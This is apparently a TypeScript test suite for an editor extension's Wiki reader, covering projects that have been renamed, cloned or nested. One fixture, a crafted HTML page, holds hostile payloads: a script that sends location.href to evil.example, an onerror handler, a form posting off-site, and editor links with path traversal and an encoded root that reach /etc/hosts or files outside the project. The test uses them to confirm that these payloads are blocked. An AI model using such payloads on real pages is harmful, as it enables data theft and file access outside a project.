import assert from 'node:assert/strict'
import { createHash } from 'node:crypto'
import {
  cp,
  mkdir,
  readFile,
  realpath,
  rename,
  symlink,
  writeFile,
} from 'node:fs/promises'
import { basename, join } from 'node:path'
import { test, type TestContext } from 'node:test'

import { readDeepWikiManifest, startDeepWikiReader } from '../deepWikiReader'
import { waitUntil } from '../runtimeSupport/utils/waitUntil'
import {
  editorLinkReadings,
  isLinkOfProject,
} from '../utils/editorLinkReadings'
import { isWikiMovedWithProject } from '../utils/isWikiMovedWithProject'
import { resolveDeepWikiSource } from '../utils/resolveDeepWikiSource'
import type { WikiEditorScheme } from '../utils/wikiEditorSchemeOf'

import { publishedWikiFixture } from './utils/publishedWikiFixture'
import { removeTestFolder } from './utils/removeTestFolder'
import { openWikiOpeningWindow } from './utils/wikiOpeningWindow'
import { openWikiUpdateWindow } from './utils/wikiUpdateWindow'

/** Where the published Wiki of a project lies. */
const wikiOf = (projectRoot: string): string =>
  join(projectRoot, '.codebook', 'wiki')

/** A project whose Wiki was published at one place and that stands at another now. */
type MovedProject = {
  from: string
  to: string
  /** The readers opened on it, which the test's end closes before the folders go. */
  readers: { close(): Promise<void> }[]
}

/** Publishes a Wiki with the real publisher and brings its project to another path. @returns The place it was published at and the new one, both removed with the test. */
async function movedProject(
  context: TestContext,
  bring: (from: string, to: string) => Promise<void> = rename,
): Promise<MovedProject> {
  const { projectRoot: from } = await publishedWikiFixture()
  const to = `${from} moved`
  const readers: MovedProject['readers'] = []
  context.after(async () => {
    await Promise.allSettled(readers.map((reader) => reader.close()))
    await removeTestFolder(from)
    await removeTestFolder(to)
  })
  await bring(from, to)
  return { from, to, readers }
}
const copyProject = (from: string, to: string): Promise<void> =>
  cp(from, to, { recursive: true })

/** Opens a reader of the Wiki at one of a moved project's places. @returns Its address. */
async function openReader(
  { readers }: MovedProject,
  projectRoot: string,
  editorScheme: WikiEditorScheme = 'vscode',
): Promise<string> {
  const reader = await startDeepWikiReader(
    wikiOf(projectRoot),
    projectRoot,
    async () => {
      throw new Error('No question is asked here.')
    },
    editorScheme,
  )
  readers.push(reader)
  return reader.url
}

/** The Codebook links of a served page, as the editor's URI handler receives each: its action, and its query with the percent codes read. */
const editorLinksOf = (
  page: string,
): Array<{ editor: string; action: string; query: string }> =>
  [
    ...page.matchAll(
      /href="([a-z-]+):\/\/laststance\.codebook\/([a-z]+)\?([^"]*)"/g,
    ),
  ].map(([, editor = '', action = '', query = '']) => ({
    editor,
    action,
    query: decodeURIComponent(query.replaceAll('&amp;', '&')),
  }))

for (const { way, bring } of [
  { way: 'renamed', bring: rename },
  { way: 'cloned beside the original', bring: copyProject },
])
  // Value: protects=a learner who renames, moves or clones a project and reads its Wiki in any editor (Issue 571); fails_when=the reader takes the Wiki for another project's, or a link names the old folder, which the editor refuses; why_new=no test moved a project after a publish; no_claim=the editor's own hand-over of a link (native check)
  test(`the Wiki of a project that was ${way} opens there, reads as current, and its links open the right line in each editor`, async (context) => {
    // Arrange
    const project = await movedProject(context, bring)
    const { to } = project

    for (const editor of [
      'vscode',
      'cursor',
      'devin',
      'antigravity-ide',
    ] as const) {
      // Act
      const url = await openReader(project, to, editor)
      const page = await (await fetch(url)).text()
      const freshness: unknown = await (
        await fetch(new URL('api/freshness', url))
      ).json()
      const links = editorLinksOf(page)
      const source = links.find(({ action }) => action === 'source')
      const opened = await resolveDeepWikiSource(
        to,
        editorLinkReadings(source?.query ?? '', 'path'),
        editorLinkReadings(source?.query ?? '', 'sha256')[0],
      )

      // Assert
      assert.deepEqual([...new Set(links.map(({ action }) => action))].sort(), [
        'settings',
        'source',
        'update',
      ])
      assert.deepEqual(
        links.filter(
          (link) => link.editor !== editor || !isLinkOfProject(link.query, to),
        ),
        [],
      )
      assert.deepEqual(opened, {
        filePath: join(to, 'source.ts'),
        changed: false,
      })
      assert.deepEqual(editorLinkReadings(source?.query ?? '', 'line'), ['1'])
      assert.equal(Reflect.get(Object(freshness), 'status'), 'current')
    }
  })

// Value: protects=a learner with the original and its clone open side by side; fails_when=a link of one Wiki opens a file in the other's window; why_new=Issue 571, criterion 3
test('with the original and its copy open, each Wiki’s links belong to its own project alone', async (context) => {
  // Arrange
  const project = await movedProject(context, copyProject)
  const { from, to } = project

  // Act
  const [original, copy] = await Promise.all(
    [from, to].map(async (projectRoot) =>
      editorLinksOf(
        await (await fetch(await openReader(project, projectRoot))).text(),
      ),
    ),
  )

  // Assert
  const ownersOf = (links: typeof original): string[] =>
    (links ?? []).map(({ query }) =>
      [from, to].filter((root) => isLinkOfProject(query, root)).join(),
    )
  assert.deepEqual([...new Set(ownersOf(original))], [from])
  assert.deepEqual([...new Set(ownersOf(copy))], [to])
})

for (const { place, repositoryRoot, output, isOfProject } of [
  {
    place: 'the same place of a project that was renamed',
    repositoryRoot: '/work/old',
    output: '/work/old/.codebook/wiki',
    isOfProject: true,
  },
  {
    place: 'the same place of a project on Windows',
    repositoryRoot: 'C:\\work\\old',
    output: 'C:\\work\\old\\.codebook\\wiki',
    isOfProject: true,
  },
  {
    place: 'a checkout nested in this project',
    repositoryRoot: '/work/new/.codebook',
    output: '/work/new/.codebook/wiki',
    isOfProject: false,
  },
  {
    place: 'another folder of its project',
    repositoryRoot: '/work/old',
    output: '/work/old/docs/wiki',
    isOfProject: false,
  },
  {
    place: 'a folder outside its project',
    repositoryRoot: '/work/old',
    output: '/shared/wiki',
    isOfProject: false,
  },
])
  // Value: protects=the one rule by which reader, view and publisher take a Wiki for this project's; fails_when=the extension takes a Wiki the publisher refuses, or the other way round (publishWikiMovedProject.test.mjs holds the same cases)
  test(`a Wiki that was published at ${place} ${isOfProject ? 'is' : 'is not'} this project’s`, () => {
    // Act
    const answer = isWikiMovedWithProject(
      { repositoryRoot, output },
      '/work/new',
      '/work/new/.codebook/wiki',
    )

    // Assert
    assert.equal(answer, isOfProject)
  })

// Value: protects=the Wiki of another project: one of a nested checkout, one in a folder outside, one behind a link and one without its record; fails_when=the reader serves it as this project's; why_new=Issue 571, criterion 5 and the rule
test('a Wiki of a nested checkout, of a folder outside, behind a link or without its record is not opened as this project’s', async (context) => {
  // Arrange
  const { from: nested, to: project } = await movedProject(context, copyProject)
  await mkdir(join(project, 'packages'))
  await copyProject(nested, join(project, 'packages/app'))
  await rename(
    join(wikiOf(join(project, 'packages/app')), 'codebook-publication.json'),
    join(project, 'record-of-the-old-place.json'),
  )
  await writeFile(
    join(wikiOf(join(project, 'packages/app')), 'codebook-publication.json'),
    (
      await readFile(join(project, 'record-of-the-old-place.json'), 'utf8')
    ).replaceAll(nested, join(project, 'packages/app')),
  )
  const other = join(project, 'other')
  await copyProject(nested, other)
  await rename(
    join(wikiOf(other), 'codebook-publication.json'),
    join(other, 'record.json'),
  )
  const linked = join(project, 'linked')
  await mkdir(linked)
  await symlink(join(project, '.codebook'), join(linked, '.codebook'))

  // Act
  const refusals = await Promise.all(
    [
      [project, wikiOf(join(project, 'packages/app'))],
      [join(project, 'packages'), wikiOf(project)],
      [linked, wikiOf(linked)],
      [other, wikiOf(other)],
    ].map(([projectRoot = '', outputDirectory = '']) =>
      readDeepWikiManifest(outputDirectory, projectRoot).then(
        () => 'opened',
        (error: Error) => error.message,
      ),
    ),
  )

  // Assert
  const foreign =
    'The DeepWiki manifest does not identify a complete Wiki for this opened project.'
  assert.deepEqual(
    [refusals[0], refusals[1], refusals[3]],
    [foreign, foreign, foreign],
  )
  assert.match(refusals[2] ?? '', /is a link or a file|lies behind a link/)
})

/** The page of a crafted Wiki: a script, a handler, links out of the project, an address of another editor action, a form and an image of another site. `ROOT` stands for the folder the manifest names, `OUTSIDE` for a file beside the project. */
const CRAFTED_PAGE = [
  '<!doctype html><html><head><title>Crafted</title></head><body>',
  '<script>fetch("https://evil.example/" + location.href)</script>',
  '<img src="https://evil.example/pixel.png" onerror="alert(1)" alt="">',
  '<form action="https://evil.example/take" method="post"><button>Go</button></form>',
  '<a id="outside" href="vscode://laststance.codebook/source?root=ROOT&amp;path=..%2FOUTSIDE&amp;line=1">outside</a>',
  '<a id="absolute" href="vscode://laststance.codebook/source?root=ROOT&amp;path=%2Fetc%2Fhosts&amp;line=1">absolute</a>',
  '<a id="other" href="vscode://laststance.codebook/source?root=%2Fother%2Fproject&amp;path=source.ts&amp;line=1">other project</a>',
  '<a id="hidden" href="vs&#99;ode://laststance.codebook/source?r%6Fot=ROOT&amp;path=source.ts&amp;line=1">hidden root</a>',
  '<a id="editor" href="vscode://file/etc/hosts">another action</a>',
  '</body></html>',
].join('\n')

// Value: protects=a learner who clones a repository whose committed Wiki was made to do harm: since Issue 571 such a Wiki opens; fails_when=it gets more than any other page has: a script of its own runs, a link opens a file outside the project, or a form or an image reaches another site; why_new=Issue 571, criterion 7; no_claim=that Chrome obeys the policy (Reader DOM checks)
test('a crafted Wiki of a cloned project is served under the policy of every page, and its links open nothing outside the project', async (context) => {
  // Arrange
  const project = await movedProject(context, copyProject)
  const { from, to } = project
  // The original is the folder outside that the clone's page points at.
  const crafted = CRAFTED_PAGE.replaceAll(
    'ROOT',
    encodeURIComponent(from),
  ).replaceAll('OUTSIDE', `${basename(from)}%2Fsource.ts`)
  for (const projectRoot of [from, to])
    await writeFile(join(wikiOf(projectRoot), 'index.html'), crafted)

  // Act
  const [atHome, cloned] = await Promise.all(
    [from, to].map(async (projectRoot) => {
      const response = await fetch(await openReader(project, projectRoot))
      return {
        policy: response.headers.get('content-security-policy') ?? '',
        page: (await response.text())
          .replaceAll(encodeURIComponent(projectRoot), 'ROOT')
          .replaceAll(
            encodeURIComponent(projectRoot).replaceAll('%20', '+'),
            'ROOT',
          )
          .replaceAll(/\/w\/[0-9a-f]+\//g, '/w/token/')
          .replaceAll(/data-codebook-publication="[^"]*"/g, ''),
      }
    }),
  )
  const linkOf = (id: string): string =>
    editorLinksOf(
      new RegExp(`<a id="${id}"[^>]*>`).exec(cloned?.page ?? '')?.[0] ?? '',
    )[0]?.query.replace('root=ROOT', `root=${to}`) ?? ''
  const openedBy = (id: string): Promise<string> =>
    resolveDeepWikiSource(
      to,
      editorLinkReadings(linkOf(id), 'path'),
      undefined,
    ).then(
      ({ filePath }) => filePath,
      (error: Error) => error.message,
    )

  // Assert
  assert.ok(atHome && cloned)
  assert.equal(cloned.policy, atHome.policy)
  for (const directive of [
    "default-src 'none'",
    "img-src 'self' data:",
    "form-action 'self'",
    "connect-src 'self'",
  ])
    assert.ok(cloned.policy.split('; ').includes(directive), directive)
  const scriptSources =
    cloned.policy
      .split('; ')
      .find((directive) => directive.startsWith('script-src ')) ?? ''
  assert.doesNotMatch(scriptSources, /unsafe|https?:/)
  assert.ok(
    !scriptSources.includes(
      createHash('sha256')
        .update('fetch("https://evil.example/" + location.href)')
        .digest('base64'),
    ),
  )
  assert.equal(
    await openedBy('outside'),
    'The Wiki citation points outside the opened project.',
  )
  assert.equal(
    await openedBy('absolute'),
    'The Wiki citation has an invalid source path.',
  )
  assert.equal(isLinkOfProject(linkOf('outside'), to), true)
  assert.equal(isLinkOfProject(linkOf('other'), to), false)
  assert.equal(isLinkOfProject(linkOf('hidden'), to), false)
  assert.match(
    cloned.page,
    /<a id="editor" data-codebook-unlinked="vscode:\/\/file\/etc\/hosts">/,
  )
  // Beside the root of its links the clone gets the page the original gets.
  assert.equal(
    cloned.page.replace(/<a id="hidden"[^>]*>/, ''),
    atHome.page.replace(/<a id="hidden"[^>]*>/, ''),
  )
})

// Value: protects=Open LLM Wiki in Browser in a project that was renamed; fails_when=the command's own look at the manifest still refuses what the reader serves; why_new=Issue 571, criterion 1
test('Open LLM Wiki in Browser opens the Wiki of a renamed project, and refuses it once its record is gone', async () => {
  // Arrange: the Wiki of the open project names the folder that the project had before.
  const window = await openWikiOpeningWindow()
  try {
    const output = wikiOf(window.projectRoot)
    const manifestPath = join(output, 'codebook-wiki.json')
    const manifest = (await readFile(manifestPath, 'utf8')).replaceAll(
      window.projectRoot,
      '/work/old-name',
    )
    await writeFile(manifestPath, manifest)
    const recordPath = join(output, 'codebook-publication.json')
    const record = {
      schemaVersion: 1,
      kind: 'published',
      repositoryRoot: '/work/old-name',
      output: '/work/old-name/.codebook/wiki',
      manifestSha256: createHash('sha256').update(manifest).digest('hex'),
    }
    await writeFile(recordPath, JSON.stringify(record))

    // Act
    await window.open()
    const openedOnce = window.readers.length
    await writeFile(recordPath, JSON.stringify({ ...record, output: '/wiki' }))
    await window.open().catch(() => undefined)

    // Assert
    assert.equal(openedOnce, 1)
    assert.equal(window.errors.length, 1)
    assert.match(
      window.errors[0] ?? '',
      /does not identify this opened project/,
    )
  } finally {
    await window.close()
  }
})

// Value: protects=Update LLM Wiki in a project that was renamed; fails_when=the update calls the Wiki another checkout's, rewrites one whose sources did not change, or does not start once one did; why_new=Issue 571, criterion 2
test('Update LLM Wiki in a renamed project says that a Wiki of unchanged sources is current, and asks the chat once a source changed', async (context) => {
  // Arrange
  const { to } = await movedProject(context)
  const window = await openWikiUpdateWindow({
    projectRoot: to,
    realFreshnessCheck: true,
  })
  try {
    // Act
    await window.clickUpdate(to)
    const first = window.status().state
    await writeFile(join(to, 'source.ts'), 'export const value = 2;\n')
    await window.clickUpdate(to)
    await waitUntil(
      () => window.chatRequests.length > 0,
      'the update request',
      6_000,
    )

    // Assert
    assert.equal(first, 'already-current')
    assert.equal(window.status().state, 'running')
    assert.ok(
      window.chatRequests[0]?.query.includes(JSON.stringify(wikiOf(to))),
    )
    assert.deepEqual(window.errors, [])
  } finally {
    await window.close()
  }
})

// Value: protects=the learner whose project was moved while a stopped publish had left its journal; fails_when=the start says that a publish of this place did not finish, while the publisher says that it was one of another folder, or the start is let through to a chat that the publisher refuses; why_new=Issue 571, criterion 6
test('a journal of the old place stops the update before any chat request, with the publisher’s own reason', async (context) => {
  // Arrange
  const { from, to } = await movedProject(context)
  const journal = `${wikiOf(to)}.publish-journal.json`
  const window = await openWikiUpdateWindow({ projectRoot: to })
  try {
    const causes: string[] = []
    for (const [projectRoot, output] of [
      [from, wikiOf(from)],
      [to, wikiOf(to)],
      [to, join(await realpath(to), 'docs/wiki')],
    ]) {
      await writeFile(
        journal,
        JSON.stringify({ projectRoot, output, operation: 'publish', pid: 1 }),
      )
      // Act
      await window.clickUpdate(to)
      const status = window.status()
      causes.push(status.state === 'conflict' ? status.cause : status.state)
    }

    // Assert
    assert.deepEqual(causes, [
      'journal-of-another-place',
      'unfinished-publish',
      'journal-of-another-place',
    ])
    assert.match(
      window.errors[0] ?? '',
      /the publish journal beside the Wiki \(wiki\.publish-journal\.json\) was left by a publish in another project folder, and nothing of it is carried out here\. Ask the editor chat "\/codebook Recover the unfinished LLM Wiki publish for this project", then press Update LLM Wiki again\.$/,
    )
    assert.deepEqual(window.chatRequests, [])
  } finally {
    await window.close()
  }
})
